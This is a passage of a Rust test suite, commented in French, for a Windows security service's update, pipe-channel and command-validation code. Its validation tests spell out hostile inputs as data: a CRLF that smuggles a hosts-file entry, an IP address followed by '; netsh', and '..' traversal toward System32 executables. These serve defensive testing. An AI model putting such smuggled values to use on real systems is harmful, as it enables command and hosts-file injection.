    // Lecture pure de l'état précédent : seul EchecDepuisS, 0 pour tout le reste
    use crate::maj::echec_depuis_publie as e;
    assert_eq!(e(Some("{\"EchecDepuisS\":1799999000,\"Statut\":\"x\"}")), 1_799_999_000);
    assert_eq!(e(Some("\u{feff}{\"EchecDepuisS\":5}")), 5);
    for mal in [None, Some(""), Some("pas du json"), Some("{\"EchecDepuisS\":\"5\"}"), Some("[1]"), Some("{\"EchecDepuisS\":1e99}")] {
        assert_eq!(e(mal), 0, "{mal:?}");
    }
    torturer_texte("{\"EchecDepuisS\":1799999000,\"Controle\":\"EchecRecent\"}", &mut |t| {
        let _ = e(Some(t));
    });
}

/// T-18 : maj.json publie l'issue du contrôle en code stable (`StatutCode`), l'installation automatique appliquée par ce
/// contrôle (`AutoApplique`) et si la version annoncée serait installée par le service (`Installable`). L'issue de la page
/// Santé et du calendrier des essais en découle sans changer ; un maj.json écrit avant se relit
#[test]
fn t18_maj_code_auto_installable() {
    use crate::maj::{installable, publier_vers, Issue, StatutMaj::*};
    let controle = |code, auto, echec_precedent| crate::maj::Controle { code, auto, echec_precedent };
    let tous = [AdresseRefusee, ManifesteNonObtenu, ManifesteInvalide, AJour, ManifesteAncien, Disponible, SansCleEpinglee, InstallationRefusee, InstallationLancee, InstallationImpossible];
    let codes: Vec<&str> = tous.iter().map(|s| s.code()).collect();
    assert_eq!(codes, ["AdresseRefusee", "ManifesteNonObtenu", "ManifesteInvalide", "AJour", "ManifesteAncien", "Disponible", "SansCleEpinglee", "InstallationRefusee", "InstallationLancee", "InstallationImpossible"]);
    for s in tous {
        let issue = match s {
            AdresseRefusee | ManifesteNonObtenu | ManifesteInvalide => Issue::Echec,
            ManifesteAncien => Issue::ManifesteAncien,
            _ => Issue::Lu,
        };
        assert_eq!(s.issue(), issue, "{s:?} : issue d'avant");
        for cle in [false, true] {
            assert_eq!(installable(s, cle), (s == Disponible && cle) || s == InstallationLancee, "{s:?}, clé épinglée {cle}");
        }
    }
    // Écrit dans maj.json, à côté des champs d'avant
    let d = std::env::temp_dir().join(format!("d4t-t18-maj-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    let f = d.join("maj.json");
    let nom = "essai-t18\\maj.json";
    let lire = |f: &std::path::Path| -> serde_json::Value { serde_json::from_str(&std::fs::read_to_string(f).unwrap()).unwrap() };
    let t = 1_800_000_000i64;
    publier_vers(nom, &f, "4.4".into(), "version 4.4 disponible (installation automatique désactivée)".into(), controle(Disponible, false, false), t).unwrap();
    let v = lire(&f);
    let cle = v["CleEpinglee"].as_bool().expect("CleEpinglee");
    assert_eq!((v["StatutCode"].as_str(), v["AutoApplique"].as_bool(), v["Installable"].as_bool(), v["Controle"].as_str()), (Some("Disponible"), Some(false), Some(cle), Some("")));
    publier_vers(nom, &f, String::new(), "manifeste introuvable (404)".into(), controle(ManifesteNonObtenu, true, false), t).unwrap();
    let v = lire(&f);
    assert_eq!((v["StatutCode"].as_str(), v["AutoApplique"].as_bool(), v["Installable"].as_bool(), v["Controle"].as_str(), v["EchecDepuisS"].as_i64()),
        (Some("ManifesteNonObtenu"), Some(true), Some(false), Some("EchecRecent"), Some(t)));
    publier_vers(nom, &f, "4.4".into(), "installation de la version 4.4 en cours".into(), controle(InstallationLancee, true, false), t + 10).unwrap();
    let v = lire(&f);
    assert_eq!((v["StatutCode"].as_str(), v["Installable"].as_bool(), v["Controle"].as_str(), v["EchecDepuisS"].as_i64()), (Some("InstallationLancee"), Some(true), Some(""), Some(0)));
    publier_vers(nom, &f, "4.2".into(), "manifeste plus ancien".into(), controle(ManifesteAncien, false, false), t + 20).unwrap();
    assert_eq!(lire(&f)["Controle"].as_str(), Some("ManifesteAncien"));
    assert_eq!(lire(&f)["EchecInstallationPrecedente"].as_bool(), Some(false));
    // Audit de #308, S308-03 : échec de l'installation précédente (maj\echec.txt) publié à part du code du contrôle
    publier_vers(nom, &f, "4.3".into(), "à jour · échec de la version 4.4".into(), controle(AJour, true, true), t + 30).unwrap();
    let v = lire(&f);
    assert_eq!((v["StatutCode"].as_str(), v["EchecInstallationPrecedente"].as_bool()), (Some("AJour"), Some(true)));
    let _ = std::fs::remove_dir_all(&d);
    // maj.json écrit avant (sans ces champs) : la série d'échecs est toujours reprise
    assert_eq!(crate::maj::echec_depuis_publie(Some(r#"{"Statut":"x","Controle":"EchecRecent","EchecDepuisS":7}"#)), 7);
    // Câblage : chaque issue de `verifier` a son code ; le réglage appliqué est celui passé à la vérification
    let m = include_str!("maj.rs").replace("\r\n", "\n");
    let v = &m[m.find("fn verifier(config: &ConfigMaj").unwrap()..];
    let v = &v[..v.find("\n}\n").unwrap()];
    for (garde, code) in [("if !commun::adresse_manifeste_simple(&config.url)", "StatutMaj::AdresseRefusee"), ("telecharger(&config.url, &f_manifeste", "StatutMaj::ManifesteNonObtenu"),
        ("lire_manifeste(t.as_bytes())", "StatutMaj::ManifesteInvalide"), ("statut_comparaison(&m.version, commun::VERSION)", "StatutMaj::ManifesteAncien } else { StatutMaj::AJour }")] {
        let i = v.find(garde).unwrap_or_else(|| panic!("{garde}"));
        assert!(v[i..].find(code).is_some_and(|j| j < 250), "{garde} : {code}");
    }
    let iv = &m[m.find("fn installer_version(").unwrap()..];
    let iv = &iv[..iv.find("\n}\n").unwrap()];
    assert!(iv.contains("(installation automatique désactivée)\", m.version), StatutMaj::Disponible)"));
    assert!(iv.contains("let refus = |e: String| (v.clone(), format!(\"version {v} disponible : {e}\"), StatutMaj::InstallationRefusee);"));
    assert!(iv.contains("StatutMaj::SansCleEpinglee"));
    assert!(m.contains("let (v, s, code) = verifier(&config, config.auto);\n        publier(v, s, code, config.auto);"), "vérification à la demande");
    assert!(m.contains("let (v, s, code) = verifier(&config.maj, config.maj.auto);\n                echecs = if code.issue() == Issue::Echec"), "contrôle quotidien");
    assert!(m.contains("publier(v, s, code, config.maj.auto);"));
    let p = &m[m.find("fn publier(disponible").unwrap()..];
    let p = &p[..p.find("\n}\n").unwrap()];
    assert!(p.contains("let echec_precedent = commun::lire_fichier(&commun::dossier().join(\"maj\").join(\"echec.txt\"));"));
    assert!(p.contains("let controle = Controle { code, auto, echec_precedent: echec_precedent.is_some() };"), "S308-03 : présence d'echec.txt publiée");
}

/// Audit du 2026-11-23, A-3-4 : scénarios réels de la mise à jour (CI, job integration-maj) ajoutés et branchés ; le cas
/// du tube tenu par un autre processus (A-8-2) reste déclaré non exécuté
#[test]
fn audit_a34_scenarios_maj_declares() {
    let m = include_str!("../../tests/integration/maj.ps1");
    for cas in ["Verifier \"Manifeste plus ancien ($Precedente sous $Courante)", "Verifier \"Paquet signé par la seconde clé épinglée : signature acceptée",
        "Verifier 'Certificat expiré, sans horodatage : signature refusée (témoin)", "Verifier \"Certificat expiré, horodaté pendant sa validité : signature acceptée"] {
        assert!(m.contains(cas), "scénario absent : {cas}");
    }
    assert!(m.contains("$v.Etat.Controle -ne 'ManifesteAncien'"), "code de la page Santé contrôlé en réel");
    assert!(m.contains("NonExecute 'Service muet après l''installation (tube absent ou tenu par un autre processus)'"), "A-8-2 déclaré non exécuté");
    let pki = include_str!("../../tests/integration/maj-pki.ps1");
    assert!(pki.contains("cle-seconde.txt") && include_str!("../../tests/integration/maj-paquets.ps1").contains("Paquet \"$Nouvelle-seconde\""));
    let ci = include_str!("../../.github/workflows/ci.yml");
    assert!(ci.contains("(Get-Content \"$pki\\cle-epinglee.txt\" -Raw).Trim() + \",\" + (Get-Content \"$pki\\cle-seconde.txt\" -Raw).Trim()"), "deux clés épinglées dans les binaires de test");
}

#[test]
fn lot2_proprietes_lues_dans_le_paquet() {
    use crate::natif::proprietes_msi;
    use windows::core::PCWSTR;
    use windows::Win32::System::ApplicationInstallationAndServicing::{
        MsiCloseHandle, MsiDatabaseCommit, MsiDatabaseOpenViewW, MsiOpenDatabaseW, MsiViewExecute, MSIDBOPEN_CREATE, MSIHANDLE,
    };
    let d = dossier_test("msi");
    let f = d.join("test.msi");
    let large = |s: &str| s.encode_utf16().chain(Some(0)).collect::<Vec<u16>>();
    unsafe {
        let mut base = MSIHANDLE::default();
        assert_eq!(MsiOpenDatabaseW(PCWSTR(large(&f.to_string_lossy()).as_ptr()), MSIDBOPEN_CREATE, &mut base), 0);
        for requete in ["CREATE TABLE `Property` (`Property` CHAR(72) NOT NULL, `Value` LONGCHAR NOT NULL PRIMARY KEY `Property`)",
                        "INSERT INTO `Property` (`Property`, `Value`) VALUES ('ProductVersion', '4.4.0')",
                        "INSERT INTO `Property` (`Property`, `Value`) VALUES ('UpgradeCode', '{6F1E2B47-9C3A-4D58-8E21-4B7D0C9A3F15}')"] {
            let mut vue = MSIHANDLE::default();
            assert_eq!(MsiDatabaseOpenViewW(base, PCWSTR(large(requete).as_ptr()), &mut vue), 0, "{requete}");
            assert_eq!(MsiViewExecute(vue, MSIHANDLE::default()), 0, "{requete}");
            MsiCloseHandle(vue);
        }
        assert_eq!(MsiDatabaseCommit(base), 0);
        MsiCloseHandle(base);
    }
    assert_eq!(proprietes_msi(&f).unwrap(), ("4.4.0".to_string(), crate::maj::UPGRADE_CODE.to_string()));
    let pas_msi = d.join("pas-un-msi.msi");
    std::fs::write(&pas_msi, b"MZ").unwrap();
    assert!(proprietes_msi(&pas_msi).is_err());
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot2_retour_arriere_simule() {
    use crate::maj::{script_installation, ParametresScript, Simulation};
    let d = dossier_test("retour-arriere");
    let paquet = d.join("4.4").join("deR4Tizer.msi");
    let retour = d.join("4.3").join("deR4Tizer.msi");
    std::fs::create_dir_all(paquet.parent().unwrap()).unwrap();
    std::fs::create_dir_all(retour.parent().unwrap()).unwrap();
    std::fs::write(&paquet, b"paquet 4.4").unwrap();
    std::fs::write(&retour, b"paquet 4.3").unwrap();
    let sha_paquet = crate::hygiene::empreinte_fichier(&paquet).unwrap();
    let sha_retour = crate::hygiene::empreinte_fichier(&retour).unwrap();
    let journal = d.join("actions.txt");
    let echec = d.join("echec.txt");
    let jouer_pid = |reponse: &str, sha_paquet: &str, pid_serveur: u32| -> (Vec<String>, Option<String>) {
        let _ = std::fs::remove_file(&journal);
        let _ = std::fs::remove_file(&echec);
        let s = script_installation(&ParametresScript {
            version: "4.4", paquet: &paquet, sha_paquet, retour: &retour, sha_retour: &sha_retour, journaux: &d,
            simulation: Some(Simulation { journal: &journal, reponse, pid_serveur, pid_service: 4242 }),
        });
        let sortie = std::process::Command::new("powershell.exe").args(["-NoProfile", "-NonInteractive", "-Command", &s]).env_remove("PSModulePath").output().unwrap();
        assert!(sortie.status.success(), "{}", String::from_utf8_lossy(&sortie.stderr));
        let actions: Vec<String> = std::fs::read_to_string(&journal).unwrap_or_default().lines().map(|l| l.trim().to_string()).collect();
        let e = std::fs::read_to_string(&echec).ok();
        // Diagnostic, affiché seulement si le test échoue
        eprintln!("réponse {reponse:?} : actions {actions:?}, journal présent {}, échec {e:?}, sortie {:?}, erreurs {:?}",
            journal.exists(), String::from_utf8_lossy(&sortie.stdout), String::from_utf8_lossy(&sortie.stderr));
        (actions, e)
    };
    let jouer = |reponse: &str, sha_paquet: &str| jouer_pid(reponse, sha_paquet, 4242);
    let installer = |p: &std::path::Path| format!("installer {}", p.display());
    // Le service répond, en JSON, avec la nouvelle version : pas de retour arrière
    let (a, e) = jouer(r#"{"Ok":true,"Message":"deR4Tizer 4.4"}"#, &sha_paquet);
    assert_eq!(a, vec![installer(&paquet), "canal".into()]);
    assert!(e.is_none());
    // Le service ne répond pas en JSON valide (ou pas du tout) : retour arrière par le paquet précédent
    for reponse in ["", "\"Ok\":true deR4Tizer 4.4", r#"{"Ok":false,"Message":"deR4Tizer 4.4"}"#, r#"{"Ok":true,"Message":"deR4Tizer 4.3"}"#] {
        let (a, e) = jouer(reponse, &sha_paquet);
        assert_eq!(a, vec![installer(&paquet), "canal".into(), "canal".into(), installer(&retour)], "réponse {reponse:?}");
        assert!(e.as_deref().is_some_and(|t| t.contains("réinstallé") && t.contains("4.4")), "{e:?}");
    }
    // Réponse valide, mais le tube est tenu par un autre processus que le service (squat pendant l'arrêt de
    // l'ancien service) : échec de santé, retour arrière
    let (a, e) = jouer_pid(r#"{"Ok":true,"Message":"deR4Tizer 4.4"}"#, &sha_paquet, 5151);
    assert_eq!(a, vec![installer(&paquet), "canal".into(), "canal".into(), installer(&retour)]);
    assert!(e.as_deref().is_some_and(|t| t.contains("réinstallé")), "{e:?}");
    // Paquet modifié après vérification : rien n'est installé
    let (a, e) = jouer(r#"{"Ok":true,"Message":"deR4Tizer 4.4"}"#, &"00".repeat(32));
    assert!(a.is_empty(), "{a:?}");
    assert!(e.as_deref().is_some_and(|t| t.contains("abandonnée")));
    let _ = std::fs::remove_dir_all(&d);
}

/// Lot 5 : un client du canal qui se connecte puis se tait ne bloque plus le canal : la lecture d'une commande est
/// bornée dans le temps ; une commande normale est toujours lue
#[test]
fn lot5_canal_lecture_bornee_client_silencieux() {
    use std::io::Write;
    use std::time::{Duration, Instant};
    use windows::core::PCWSTR;
    use windows::Win32::Foundation::{CloseHandle, HANDLE};
    use windows::Win32::Storage::FileSystem::PIPE_ACCESS_DUPLEX;
    use windows::Win32::System::Pipes::{ConnectNamedPipe, CreateNamedPipeW, PIPE_READMODE_BYTE, PIPE_TYPE_BYTE, PIPE_WAIT};
    for (essai, envoi) in [("silence", None), ("commande", Some("{\"Action\":\"verification\"}\n"))] {
        let nom = format!(r"\\.\pipe\d4t-essai-lot5-{essai}-{}", std::process::id());
        let large: Vec<u16> = nom.encode_utf16().chain(Some(0)).collect();
        let tube = unsafe { CreateNamedPipeW(PCWSTR(large.as_ptr()), PIPE_ACCESS_DUPLEX, PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT, 1, 512, 512, 0, None) };
        assert!(!tube.is_invalid());
        let nom_client = nom.clone();
        let client = std::thread::spawn(move || {
            let mut c = std::fs::OpenOptions::new().read(true).write(true).open(&nom_client).unwrap();
            if let Some(t) = envoi {
                c.write_all(t.as_bytes()).unwrap();
            }
            // Le client garde la connexion ouverte sans rien envoyer de plus
            std::thread::sleep(Duration::from_secs(6));
        });
        let _ = unsafe { ConnectNamedPipe(tube, None) };
        let debut = Instant::now();
        let lu = crate::canal::lire_commande(HANDLE(tube.0), Duration::from_millis(800));
        let duree = debut.elapsed();
        assert!(duree < Duration::from_secs(3), "{essai} : lecture non bornée ({duree:?})");
        match envoi {
            None => assert!(lu.is_empty(), "silence : rien ne doit être lu"),
            Some(t) => assert_eq!(String::from_utf8_lossy(&lu), t, "commande : lue en entier"),
        }
        unsafe { let _ = CloseHandle(tube); }
        client.join().unwrap();
    }
}

/// Lot 5 : canal occupé par un autre processus au démarrage (squat) : le PID de celui qui tient le tube est lu en
/// client anonyme (jamais avec l'identité de SYSTEM), et l'alerte est critique, avec le PID et le chemin
#[test]
fn lot5_canal_squat_pid_et_alerte_critique() {
    use windows::core::PCWSTR;
    use windows::Win32::Foundation::CloseHandle;
    use windows::Win32::Storage::FileSystem::PIPE_ACCESS_DUPLEX;
    use windows::Win32::System::Pipes::{CreateNamedPipeW, PIPE_READMODE_BYTE, PIPE_TYPE_BYTE, PIPE_WAIT};
    let nom = format!(r"\\.\pipe\d4t-essai-lot5-squat-{}", std::process::id());
    let large: Vec<u16> = nom.encode_utf16().chain(Some(0)).collect();
    let tube = unsafe { CreateNamedPipeW(PCWSTR(large.as_ptr()), PIPE_ACCESS_DUPLEX, PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT, 1, 512, 512, 0, None) };
    assert!(!tube.is_invalid());
    assert_eq!(crate::canal::pid_serveur_anonyme(&nom), Some(std::process::id()));
    unsafe { let _ = CloseHandle(tube); }
    assert_eq!(crate::canal::pid_serveur_anonyme(&nom), None, "tube fermé : aucun PID");
    let a = crate::canal::alerte_squat(Some(4242), r"C:\Users\x\AppData\squat.exe");
    assert_eq!(a.niveau, "Critique");
    assert_eq!(a.pid, Some(4242));
    assert!(a.raisons.contains("4242") && a.raisons.contains(r"C:\Users\x\AppData\squat.exe"), "{}", a.raisons);
    let inconnu = crate::canal::alerte_squat(None, "");
    assert_eq!(inconnu.niveau, "Critique");
    // Revue : alerte de squat seulement quand le nom est déjà pris à la création de la première instance
    use crate::canal::squat;
    assert!(squat(5), "ERROR_ACCESS_DENIED : nom déjà pris");
    assert!(squat(231), "ERROR_PIPE_BUSY : nom pris par un tube à instances limitées");
    assert!(!squat(8), "ERROR_NOT_ENOUGH_MEMORY : autre erreur");
    assert!(!squat(0));
    // Code réellement rendu par Windows quand un autre processus tient déjà le nom, qu'il limite ou non le nombre
    // d'instances : la décision s'appuie sur ce constat
    use windows::Win32::Storage::FileSystem::FILE_FLAG_FIRST_PIPE_INSTANCE;
    for max in [1u32, 255] {
        let nom = format!(r"\\.\pipe\d4t-essai-lot5-pris-{max}-{}", std::process::id());
        let large: Vec<u16> = nom.encode_utf16().chain(Some(0)).collect();
        let tenu = unsafe { CreateNamedPipeW(PCWSTR(large.as_ptr()), PIPE_ACCESS_DUPLEX, PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT, max, 512, 512, 0, None) };
        assert!(!tenu.is_invalid());
        let second = unsafe { CreateNamedPipeW(PCWSTR(large.as_ptr()), PIPE_ACCESS_DUPLEX | FILE_FLAG_FIRST_PIPE_INSTANCE, PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT, 255, 512, 512, 0, None) };
        let code = (windows::core::Error::from_win32().code().0 as u32) & 0xFFFF;
        assert!(second.is_invalid(), "nom déjà pris : création refusée");
        assert!(squat(code), "instances maximales {max} : code {code}, pas reconnu comme squat");
        unsafe { let _ = CloseHandle(tenu); }
    }
}

// ------------------------------------------------------------ phase 1 : autorisation, validation, débit du canal

fn commande_json(j: &str) -> crate::commun::Commande {
    serde_json::from_str(j).unwrap_or_else(|e| panic!("{j} : {e}"))
}

#[test]
fn phase1_autorisation_par_commande() {
    use crate::validation::{autorisee, Client, ACTIONS};
    for a in ACTIONS {
        assert!(autorisee(a, Client::Systeme) && autorisee(a, Client::Administrateur), "{a} : SYSTEM et administrateurs");
        assert_eq!(autorisee(a, Client::Autre), *a == "verification", "{a} : un client « autre » ne peut que demander la version");
    }
    for inconnue in ["", "Tuer", "tuer ", "panique\n", "toutDebloquer2", "executer"] {
        for c in [Client::Systeme, Client::Administrateur, Client::Autre] {
            assert!(!autorisee(inconnue, c), "action inconnue {inconnue:?} refusée pour {c:?}");
        }
    }
    // Admission : un client « autre » est refusé avant toute validation, sans exécution
    let r = crate::canal::admettre(br#"{"Action":"toutDebloquer"}"#, Client::Autre, true).err().expect("refus");
    assert!(!r.ok && r.message.contains("non autorisée"), "{}", r.message);
    assert!(crate::canal::admettre(br#"{"Action":"verification"}"#, Client::Autre, true).is_ok());
}

#[test]
fn phase1_commandes_de_l_interface_acceptees() {
    // Formes exactes envoyées par l'interface (src/*.cs) : aucune régression
    let sid = "S-1-5-21-1111111111-2222222222-3333333333-1001";
    for j in [
        r#"{"Action":"apprentissage","Valeur":"oublier"}"#.to_string(),
        r#"{"Action":"apprentissage","Valeur":"recommencer"}"#.to_string(),
        r#"{"Action":"apprentissage","Valeur":"terminer"}"#.to_string(),
        format!(r#"{{"Action":"autoriserLecteur","Valeur":"{sid}"}}"#),
        r#"{"Action":"baseline","Valeur":"appliquer","Cible":"recommandé"}"#.to_string(),
        r#"{"Action":"baseline","Valeur":"annuler","Cible":"recommandé,renforcé"}"#.to_string(),
        r#"{"Action":"baseline","Valeur":"evaluer","Cible":""}"#.to_string(),
        r#"{"Action":"bloquer","Ip":"203.0.113.7","NomDns":"exemple.test","Raison":"flux de chrome"}"#.to_string(),
        r#"{"Action":"bloquer","Ip":"2001:db8::7","NomDns":null,"Raison":"flux de x"}"#.to_string(),
        r#"{"Action":"config","Cible":"Ips","Valeur":"true"}"#.to_string(),
        r#"{"Action":"config","Cible":"ReponseAutoRancongiciel","Valeur":"false"}"#.to_string(),
        r#"{"Action":"debloquer","Type":"hosts","Cible":"exemple.test"}"#.to_string(),
        r#"{"Action":"debloquer","Type":"parefeu","Cible":"203.0.113.7"}"#.to_string(),
        r#"{"Action":"debloquer","Type":"programme","Cible":"C:\\Outils\\x.exe"}"#.to_string(),
        r#"{"Action":"exception","Cible":"01db2f1c3a4b5c6d-00001a2b-0003"}"#.to_string(),
        r#"{"Action":"jetonApi"}"#.to_string(), r#"{"Action":"nouveauJeton"}"#.to_string(),
        r#"{"Action":"majConfig","Valeur":"{\"Auto\":false,\"Url\":\"https://exemple.test/m.json\"}"}"#.to_string(),
        r#"{"Action":"majMenaces"}"#.to_string(), r#"{"Action":"majVerifier"}"#.to_string(),
        r#"{"Action":"panique","Valeur":"on"}"#.to_string(), r#"{"Action":"panique","Valeur":"off"}"#.to_string(),
        r#"{"Action":"reglages","Valeur":"{\"Langue\":\"en\",\"Notifications\":null}"}"#.to_string(),
        r#"{"Action":"restaurer","Cible":"01db2f1c3a4b5c6d-00001a2b-0004"}"#.to_string(),
        r#"{"Action":"restaurerRepli","Cible":"01db2f1c3a4b5c6d-00001a2b-0004"}"#.to_string(),
        r#"{"Action":"testerSyslog","Valeur":"{\"Actif\":true}"}"#.to_string(),
        r#"{"Action":"toutDebloquer"}"#.to_string(),
        r#"{"Action":"notifications","Valeur":"{\"Config\":null}"}"#.to_string(),
        r#"{"Action":"testerNotifications","Valeur":"{}"}"#.to_string(),
        r#"{"Action":"tuer","Cible":"4242","Raison":"action manuelle sur x","Chemin":"C:\\P.exe","Creation":133000000000000000}"#.to_string(),
        r#"{"Action":"tuerChaine","Cible":"4242","Raison":"action manuelle sur x","Chemin":"C:\\P.exe","Creation":133000000000000000}"#.to_string(),
        r#"{"Action":"suspendre","Cible":"4242","Chemin":"C:\\P.exe","Creation":133000000000000000}"#.to_string(), r#"{"Action":"reprendre","Cible":"4242","Chemin":"C:\\P.exe","Creation":133000000000000000}"#.to_string(),
        r#"{"Action":"quarantaine","Cible":"C:\\Users\\x\\Downloads\\outil.exe","Raison":"action manuelle sur outil"}"#.to_string(),
        r#"{"Action":"isolerProgramme","Cible":"D:\\Jeux\\jeu.exe","Raison":"action manuelle sur jeu"}"#.to_string(),
        r#"{"Action":"verification"}"#.to_string(),
    ] {
        assert_eq!(crate::validation::valider(&commande_json(&j)), Ok(()), "{j}");
    }
}

#[test]
fn phase1_champs_invalides_refuses() {
    use crate::validation::valider;
    let long = "a".repeat(5000);
    for (j, pourquoi) in [
        (r#"{}"#.to_string(), "action manquante"),
        (r#"{"Action":"inconnue"}"#.to_string(), "action inconnue"),
        (r#"{"Action":"bloquer","NomDns":"exemple.test\r\n203.0.113.9 banque.test"}"#.to_string(), "fin de ligne dans le nom : injection du fichier hosts"),
        (r#"{"Action":"bloquer","NomDns":"évil.test"}"#.to_string(), "nom accentué hors punycode"),
        (r#"{"Action":"bloquer","NomDns":"a..b"}"#.to_string(), "étiquette vide"),
        (r#"{"Action":"bloquer","NomDns":"-a.test"}"#.to_string(), "étiquette commençant par un tiret"),
        (r#"{"Action":"bloquer"}"#.to_string(), "ni nom ni adresse"),
        (r#"{"Action":"bloquer","Ip":"1.2.3"}"#.to_string(), "adresse tronquée"),
        (r#"{"Action":"bloquerIp","Ip":"203.0.113.7 ; netsh"}"#.to_string(), "adresse suivie d'une commande"),
        (r#"{"Action":"debloquer","Type":"autre","Cible":"x"}"#.to_string(), "type inconnu"),
        (r#"{"Action":"debloquer","Type":"parefeu","Cible":"exemple.test"}"#.to_string(), "pare-feu : adresse attendue"),
        (r#"{"Action":"debloquer","Type":"programme","Cible":"x.exe"}"#.to_string(), "chemin relatif"),
        (r#"{"Action":"config","Cible":"Defender","Valeur":"false"}"#.to_string(), "réglage inconnu"),
        (r#"{"Action":"config","Cible":"Ips","Valeur":"oui"}"#.to_string(), "valeur non booléenne"),
        (r#"{"Action":"reglages","Valeur":"pas du json"}"#.to_string(), "objet JSON attendu"),
        (r#"{"Action":"tuer","Cible":"4"}"#.to_string(), "PID de System"),
        (r#"{"Action":"tuer","Cible":"0"}"#.to_string(), "PID nul"),
        (r#"{"Action":"tuer","Cible":"-1"}"#.to_string(), "PID négatif"),
        (r#"{"Action":"quarantaine","Cible":"\\\\serveur\\partage\\x.exe"}"#.to_string(), "chemin réseau"),
        (r#"{"Action":"quarantaine","Cible":"\\\\?\\C:\\x.exe"}"#.to_string(), "chemin d'appareil"),
        (r#"{"Action":"quarantaine","Cible":"C:\\x\u0000.exe"}"#.to_string(), "caractère NUL"),
        (r#"{"Action":"isolerProgramme","Cible":"C:\\x\\..\\Windows\\System32\\svchost.exe"}"#.to_string(), "élément .. (contournement du refus du dossier Windows)"),
        (r#"{"Action":"quarantaine","Cible":"C:\\x\\..\\y.exe"}"#.to_string(), "élément .."),
        (r#"{"Action":"isolerProgramme","Cible":"C:\\.\\Windows\\System32\\cmd.exe"}"#.to_string(), "élément « . »"),
        (r#"{"Action":"isolerProgramme","Cible":"C:\\\\Windows\\System32\\cmd.exe"}"#.to_string(), "élément vide"),
        (r#"{"Action":"isolerProgramme","Cible":"C:\\Windows.\\System32\\cmd.exe"}"#.to_string(), "élément terminé par un point"),
        (r#"{"Action":"isolerProgramme","Cible":"C:\\Windows \\System32\\cmd.exe"}"#.to_string(), "élément terminé par une espace"),
        (r#"{"Action":"quarantaine","Cible":"C:\\x\\a.exe:flux"}"#.to_string(), "flux de données"),
        (r#"{"Action":"quarantaine","Cible":"C:\\x\\"}"#.to_string(), "dossier, pas un fichier"),
        (r#"{"Action":"isolerProgramme","Cible":"programme.exe"}"#.to_string(), "chemin relatif"),
        (r#"{"Action":"restaurer","Cible":"../../x"}"#.to_string(), "identifiant avec séparateurs"),
        (r#"{"Action":"panique","Valeur":"peut-être"}"#.to_string(), "valeur de panique"),
        (r#"{"Action":"baseline","Valeur":"supprimer","Cible":"recommandé"}"#.to_string(), "opération de baseline inconnue"),
        (r#"{"Action":"baseline","Valeur":"appliquer","Cible":"recommandé;x"}"#.to_string(), "sélection de baseline invalide"),
        (r#"{"Action":"apprentissage","Valeur":"tout"}"#.to_string(), "apprentissage inconnu"),
        (r#"{"Action":"autoriserLecteur","Valeur":"Administrateurs"}"#.to_string(), "SID attendu"),
        (format!(r#"{{"Action":"quarantaine","Cible":"C:\\{long}"}}"#), "cible trop longue"),
        (format!(r#"{{"Action":"reglages","Valeur":"{{{}}}"}}"#, "a".repeat(40000)), "valeur trop longue"),
        (r#"{"Action":"reglages","Valeur":"{\u0007}"}"#.to_string(), "caractère de contrôle dans la valeur"),
    ] {
        assert!(valider(&commande_json(&j)).is_err(), "{pourquoi} : devait être refusé ({})", j.chars().take(120).collect::<String>());
    }
    // Raison : normalisée, jamais une cause de refus (un programme nommé avec une fin de ligne reste blocable)
    let mut c = commande_json(r#"{"Action":"tuer","Cible":"4242","Raison":"action manuelle sur x\r\nfaux","Chemin":"C:\\P.exe","Creation":133000000000000000}"#);
    crate::validation::normaliser(&mut c);
    assert_eq!(c.raison.as_deref(), Some("action manuelle sur x  faux"));
    assert_eq!(valider(&c), Ok(()));
    let mut l = commande_json(&format!(r#"{{"Action":"verification","Raison":"{}"}}"#, "r".repeat(2000)));
    crate::validation::normaliser(&mut l);
    assert_eq!(l.raison.unwrap().chars().count(), crate::validation::MAX_RAISON);
}

#[test]
fn phase1_fichier_hosts_sans_injection() {
    let noms = vec!["Exemple.Test.".to_string(), "a.test\r\n203.0.113.9 banque.test".to_string(), "évil.test".to_string(), "b.test".to_string()];
    assert_eq!(crate::blocage::lignes_du_bloc(&noms), vec!["exemple.test", "b.test"], "noms invalides écartés, valides en minuscules");
}

/// Audit SEC-005, SEC-006, AUD5-05, AUD5-06 : le fichier hosts était entièrement décodé et filtré en ASCII (lignes
/// de l'utilisateur altérées), un début de bloc sans fin faisait perdre la suite, et l'écriture n'était pas atomique.
/// Les lignes hors du bloc sont maintenant recopiées octet pour octet.
#[test]
fn audit_fichier_hosts_lignes_de_l_utilisateur_intactes() {
    use crate::blocage::{nouveau_contenu, DEBUT_BLOC, FIN_BLOC};
    let d = |v: &[&str]| v.iter().map(|x| x.to_string()).collect::<Vec<_>>();
    let utilisateur = "# serveur du café, étage 2\r\n192.168.1.20\tnas.local\r\n".as_bytes();
    // Sans bloc ni domaine : contenu identique, octet pour octet (y compris sans fin de ligne finale)
    assert_eq!(nouveau_contenu(utilisateur, &[]).unwrap(), utilisateur);
    assert_eq!(nouveau_contenu(b"10.0.0.1 a", &[]).unwrap(), b"10.0.0.1 a");
    // Bloc ajouté : lignes de l'utilisateur intactes devant
    let n = nouveau_contenu(utilisateur, &d(&["Exemple.Test"])).unwrap();
    assert!(n.starts_with(utilisateur));
    assert_eq!(&n[utilisateur.len()..], format!("{DEBUT_BLOC}\r\n127.0.0.1\texemple.test\r\n{FIN_BLOC}\r\n").as_bytes());
    // Bloc existant remplacé, lignes avant et après gardées telles quelles
    let avec = [utilisateur, format!("{DEBUT_BLOC}\r\n127.0.0.1\tancien.test\r\n{FIN_BLOC}\r\n").as_bytes(), "# après, déjà là\r\n".as_bytes()].concat();
    let n = nouveau_contenu(&avec, &d(&["b.test"])).unwrap();
    let t = String::from_utf8(n).unwrap();
    assert!(t.starts_with("# serveur du café, étage 2\r\n192.168.1.20\tnas.local\r\n# après, déjà là\r\n"), "{t:?}");
    assert!(t.contains("127.0.0.1\tb.test") && !t.contains("ancien.test"));
    // Bloc retiré quand il n'y a plus de domaine
    assert_eq!(nouveau_contenu(&avec, &[]).unwrap(), [utilisateur, "# après, déjà là\r\n".as_bytes()].concat());
    // Faux début de bloc sans fin : ligne de l'utilisateur, rien n'est perdu après
